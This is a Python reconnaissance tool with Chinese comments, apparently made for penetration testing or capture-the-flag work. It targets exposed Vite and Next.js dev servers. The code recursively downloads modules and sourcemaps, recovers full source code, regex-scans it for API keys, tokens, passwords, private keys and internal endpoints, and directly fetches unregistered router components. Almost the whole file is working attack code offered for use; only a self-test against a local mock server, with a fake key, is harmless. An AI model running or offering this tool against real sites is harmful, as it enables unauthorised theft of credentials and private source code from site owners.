#!/usr/bin/env python3
"""srcmap.py —— 前端 dev server / sourcemap 源码收割（未注册路由也照样能读）

【触发条件（只看观察到的形状）】
  · 站点是 Vite/Next/SvelteKit dev server（响应头带 `vite`、页面有 `/@vite/client`、
    `_next/static/`），生产构建没关 dev server；
  · 页面 HTML 只给入口 chunk，但 `/src/*.tsx`、`/@fs/*` 能直接 200；
  · JS 结尾有 `//# sourceMappingURL=...`，map 里带 `sourcesContent`（源码全文）。

【核心判据】
  1. dev server 的模块图是**可枚举**的：从入口文件按 import 递归走，
     `router.ts` 里 import 了但没注册的组件仍然能被直接 GET（"未注册 ≠ 不可访问"）。
  2. sourcemap 的 `sourcesContent` 等于源码，比反混淆快一个数量级：
     密钥/内部域名/被注释掉的接口/私有路由全在里面。
  3. 秘密扫描按"高价值 + 可验证"排序：先 API base/内部 host/密钥，再注释、
     再 TODO；不要把所有长字符串都当 secret（噪声会淹没真信号）。

用法:
  srcmap.py vite --url http://h:5173 [--out dir] [--depth 3]
  srcmap.py next --url http://h:3000
  srcmap.py routes --url http://h:5173 [--router src/router.ts] [--try]
  srcmap.py --selftest
退出码: 0 收割到源码/秘密或未注册路由可访问 / 3 没有发现 / 1 参数错误
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

SECRET_PATTERNS = [
    (re.compile(r"(?:api[_-]?key|apikey|secret|token|password)\s*[:=]\s*['\"]([^'\"]{6,80})['\"]",
                re.I), "secret"),
    (re.compile(r"https?://[A-Za-z0-9._\-]+(?::\d+)?/(?:api|internal|admin)[A-Za-z0-9_/\-]*"), "endpoint"),
    (re.compile(r"['\"](/(?:api|internal|admin|private|ops)/[A-Za-z0-9_/\-{}]{2,60})['\"]"), "route"),
    (re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----"), "private-key"),
]


def fetch(url: str, timeout: int = 15) -> tuple[int, bytes, dict]:
    req = urllib.request.Request(url, headers={"User-Agent": "srcmap/1"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(), dict(e.headers or {})
        except Exception:  # noqa: BLE001
            return e.code, b"", {}
    except Exception as e:  # noqa: BLE001
        return 0, str(e).encode(), {}


def join(base: str, spec: str) -> str:
    if spec.startswith("http"):
        return spec
    return urllib.parse.urljoin(base, spec)


IMPORT_RE = re.compile(r"""(?:from\s*|import\s*\(\s*)['"]([^'"]+)['"]""")


def resolve_fetch(base: str, spec: str) -> tuple[str, int, bytes, dict]:
    """dev server 的 import 常省略扩展名：逐个补全试。"""
    cands = [spec]
    if not re.search(r"\.\w+$", spec):
        cands += [spec + e for e in (".tsx", ".ts", ".jsx", ".js", ".mjs")]
    for c in cands:
        st, body, hdrs = fetch(join(base, c))
        if st == 200 and body:
            return c, st, body, hdrs
    return spec, 0, b"", {}
MAP_RE = re.compile(r"//[#@]\s*sourceMappingURL=([^\s'\"]+)")


def decode_map(text: str) -> dict[str, str]:
    try:
        d = json.loads(text)
    except Exception:  # noqa: BLE001
        return {}
    out = {}
    for src, content in zip(d.get("sources", []), d.get("sourcesContent") or []):
        if content:
            out[src] = content
    return out


def scan_text(text: str) -> list[tuple[str, str]]:
    hits = []
    for rx, kind in SECRET_PATTERNS:
        for m in rx.finditer(text):
            val = m.group(1) if m.groups() else m.group(0)
            hits.append((kind, val[:160]))
    return hits


def crawl_vite(base: str, depth: int, outdir: str) -> tuple[set[str], list[tuple[str, str]], dict[str, str]]:
    """返回 (已访问模块, 秘密, 源码文件)。"""
    seen, files, secrets = set(), {}, []
    queue = [("/", 0), ("/@vite/client", 0)]
    st, html, _ = fetch(join(base, "/"))
    if st == 200:
        text = html.decode("utf-8", "replace")
        for m in re.finditer(r"""(?:src|href)=(?:['"]([^'"]+\.(?:tsx|jsx|mjs|js|ts))['"]"""
                             r"""|([^\s>]+\.(?:tsx|jsx|mjs|js|ts)))""", text):
            queue.append((m.group(1) or m.group(2), 0))
        for m in re.finditer(r"""import\s*\(\s*['"]([^'"]+)['"]""", text):
            queue.append((m.group(1), 0))
        secrets += scan_text(text)
        print(f"[entry] / → {st}, {len(html)}B")
    while queue:
        spec, d = queue.pop(0)
        if d > depth or spec in seen:
            continue
        seen.add(spec)
        spec, st, body, hdrs = resolve_fetch(base, spec)
        if st != 200 or not body:
            continue
        text = body.decode("utf-8", "replace")
        if spec.endswith(".map") or hdrs.get("Content-Type", "").startswith("application/json"):
            got = decode_map(text)
            for src, content in got.items():
                files[src] = content
                secrets += scan_text(content)
            continue
        if "javascript" in hdrs.get("Content-Type", "") or spec.endswith(
                (".js", ".ts", ".tsx", ".jsx", ".mjs", ".vue", ".svelte")):
            files[spec] = text
            secrets += scan_text(text)
            print(f"  [mod] {spec:<44} {len(body):>7}B")
            for m in IMPORT_RE.finditer(text):
                s = m.group(1)
                if s.startswith(".") or s.startswith("/") or s.startswith("@fs/"):
                    nxt = os.path.normpath(os.path.join(os.path.dirname(spec), s)) \
                        if s.startswith(".") else s
                    if "/@" not in nxt:
                        queue.append((nxt, d + 1))
            mm = MAP_RE.search(text)
            if mm:
                queue.append((mm.group(1), d))
    if outdir:
        os.makedirs(outdir, exist_ok=True)
        for name, content in files.items():
            p = os.path.join(outdir, re.sub(r"[^A-Za-z0-9_.\-]", "_", name))
            open(p, "w", encoding="utf-8", errors="replace").write(content)
        print(f"[out] {len(files)} 个源码文件 → {outdir}/")
    return seen, secrets, files


def cmd_vite(a) -> int:
    mods, secrets, files = crawl_vite(a.url, a.depth, a.out)
    print(f"\n[stats] 模块 {len(mods)}，源码 {len(files)}，秘密候选 {len(secrets)}")
    shown = 0
    for kind, val in secrets:
        if kind in ("secret", "private-key", "endpoint"):
            print(f"  [{kind}] {val[:120]}")
            shown += 1
    if secrets and shown == 0:
        for kind, val in secrets[:8]:
            print(f"  [{kind}] {val[:120]}")
    if secrets or files:
        print("\n[next] 读 sourcemap 里的源码定位后端地址/私有路由；"
              "被 import 但未注册的组件用 `routes --try` 直接 GET。")
        return 0
    print("\n[miss] dev server 不可读。换 /@fs/<绝对路径>、检查 Server 头、"
          "或从 HTML 里的 chunk 找 .map。")
    return 3


def cmd_next(a) -> int:
    st, html, _ = fetch(a.url)
    print(f"[entry] {a.url} → {st}, {len(html)}B")
    text = html.decode("utf-8", "replace")
    chunks = sorted(set(re.findall(r"/_next/static/[^\"'\s]+?\.js", text)))
    print(f"[chunks] {len(chunks)}")
    total = 0
    secrets = []
    for c in chunks[:40]:
        stc, body, _ = fetch(join(a.url, c))
        if stc != 200:
            continue
        t = body.decode("utf-8", "replace")
        secrets += scan_text(t)
        total += len(body)
        mm = MAP_RE.search(t)
        if mm:
            stm, mb, _ = fetch(join(a.url, mm.group(1)))
            if stm == 200:
                got = decode_map(mb.decode("utf-8", "replace"))
                for src, content in list(got.items())[:20]:
                    print(f"  [map-src] {src}")
                secrets += [h for c2 in got.values() for h in scan_text(c2)]
    print(f"[stats] chunk 字节 {total:,}，秘密候选 {len(secrets)}")
    for kind, val in secrets[:12]:
        print(f"  [{kind}] {val[:120]}")
    return 0 if secrets else 3


ROUTE_REG = [
    re.compile(r"path\s*:\s*['\"]([^'\"]+)['\"]"),
    re.compile(r"<Route[^>]*path=['\"]([^'\"]+)['\"]"),
    re.compile(r"createRouter\s*\(\s*\{[^}]*routes\s*:\s*\[(.*?)\]", re.S),
]


def cmd_routes(a) -> int:
    st, html, _ = fetch(a.url)
    base = a.url
    router = a.router
    if router:
        st, body, _ = fetch(join(base, router))
        print(f"[router] {router} → {st}, {len(body)}B")
        if st != 200:
            return 3
        text = body.decode("utf-8", "replace")
    else:
        # 自动找 router 文件
        text = ""
        for cand in ("/src/router.ts", "/src/router.js", "/src/routes.ts", "/src/App.tsx",
                     "/src/main.tsx"):
            s2, b2, _ = fetch(join(base, cand))
            if s2 == 200:
                router = cand
                text = b2.decode("utf-8", "replace")
                print(f"[router] 自动命中 {cand} ({len(b2)}B)")
                break
        if not text:
            print("[miss] 没找到 router 文件；给 --router 指定")
            return 3
    imported = []
    code_only = "\n".join(ln for ln in text.splitlines()
                          if not ln.lstrip().startswith("import "))
    # import X from './Y' / import {a} from './Y'
    for m in re.finditer(r"""import\s+(?:(\w+)\s*,?\s*)?(?:\{[^}]*\})?\s*from\s*['"]([^'"]+)['"]""", text):
        binding, spec = m.group(1), m.group(2)
        if not spec.startswith("."):
            continue
        base_p = os.path.normpath(os.path.join(os.path.dirname(router), spec))
        if not re.search(r"\.\w+$", spec):
            base_p += ".tsx"
        if binding and len(re.findall(r"\b" + re.escape(binding) + r"\b", code_only)) == 0:
            imported.append(base_p)   # 只在 import 行出现 → 未注册
        elif not binding:
            imported.append(base_p)
    registered = set()
    for rx in ROUTE_REG:
        for m in rx.finditer(text):
            registered.add(m.group(1))
    print(f"[routes] 注册路由 {len(registered)}: {sorted(registered)[:8]}")
    unregistered = imported
    print(f"[imports] 未注册组件 {len(unregistered)}")
    for p in unregistered:
        print(f"  [unregistered] {p}")
    if a.try_ and unregistered:
        print("\n[try] 直接 GET 未注册组件：")
        ok = 0
        for p in unregistered:
            for prefix in ("", "/@fs/"):
                p2, st, body, hdrs = resolve_fetch(base, prefix + p if prefix else p)
                if st == 200 and body and ("javascript" in hdrs.get("Content-Type", "")
                                           or b"import" in body or b"export" in body):
                    ok += 1
                    print(f"  [200] {p2} ({len(body)}B) ← 未注册但可访问")
                    for kind, val in scan_text(body.decode("utf-8", "replace"))[:3]:
                        print(f"        [{kind}] {val[:100]}")
                    break
        return 0 if ok else 3
    return 0 if unregistered else 3


# ---------------------------------------------------------------- 自测
def selftest() -> int:
    import http.server
    import threading

    fails = 0

    def chk(name, cond, extra=""):
        nonlocal fails
        print(f"[{'PASS' if cond else 'FAIL'}] {name}{(' ' + extra) if extra else ''}")
        if not cond:
            fails += 1

    main_tsx = ("import { Router } from './router'\n"
                "import './style.css'\n"
                "export const app = 1\n")
    router_ts = ("import CoreDesign from './private/CoreDesign'\n"
                 "import Login from './views/Login'\n"
                 "export const routes = [{ path:'/login', component: Login }]\n")
    priv = "export const API_KEY='sk-test-abc123'\nexport const HIDDEN='/api/internal/export'\n"
    source_map = json.dumps({"version": 3, "sources": ["src/private/CoreDesign.tsx"],
                             "sourcesContent": [priv]})

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            routes = {
                "/": ("text/html", "<script type=module src=/src/main.tsx></script>"),
                "/@vite/client": ("application/javascript", "export const x=1"),
                "/src/main.tsx": ("application/javascript", main_tsx),
                "/src/router.ts": ("application/javascript", router_ts),
                "/src/private/CoreDesign.tsx": ("application/javascript", priv),
                "/src/main.tsx.map": ("application/json", source_map),
            }
            body = routes.get(self.path)
            if not body:
                self.send_response(404)
                self.end_headers()
                self.wfile.write(b"no")
                return
            ctype, text = body
            b = text.encode()
            self.send_response(200)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)

        def log_message(self, *args):  # noqa: D401
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{srv.server_address[1]}"
    try:
        class A:
            url = base
            depth = 3
            out = ""
        chk("vite 收割到源码与密钥", cmd_vite(A()) == 0)

        class R:
            url = base
            router = "/src/router.ts"
            try_ = True
        chk("routes 发现未注册组件并可读", cmd_routes(R()) == 0)

        class N:
            url = base
        chk("next 无 chunk 时诚实返回 3", cmd_next(N()) == 3)
    finally:
        srv.shutdown()

    print(f"\n{'全部通过' if not fails else f'失败 {fails} 个'}")
    return 0 if not fails else 1


def _cli() -> int:
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="前端 dev server / sourcemap 收割")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("vite")
    p.add_argument("--url", required=True)
    p.add_argument("--depth", type=int, default=3)
    p.add_argument("--out", default="")
    p.set_defaults(fn=cmd_vite)
    p = sub.add_parser("next")
    p.add_argument("--url", required=True)
    p.set_defaults(fn=cmd_next)
    p = sub.add_parser("routes")
    p.add_argument("--url", required=True)
    p.add_argument("--router", default="")
    p.add_argument("--try", dest="try_", action="store_true")
    p.set_defaults(fn=cmd_routes)
    a = ap.parse_args()
    return a.fn(a)


if __name__ == "__main__":
    sys.exit(_cli())
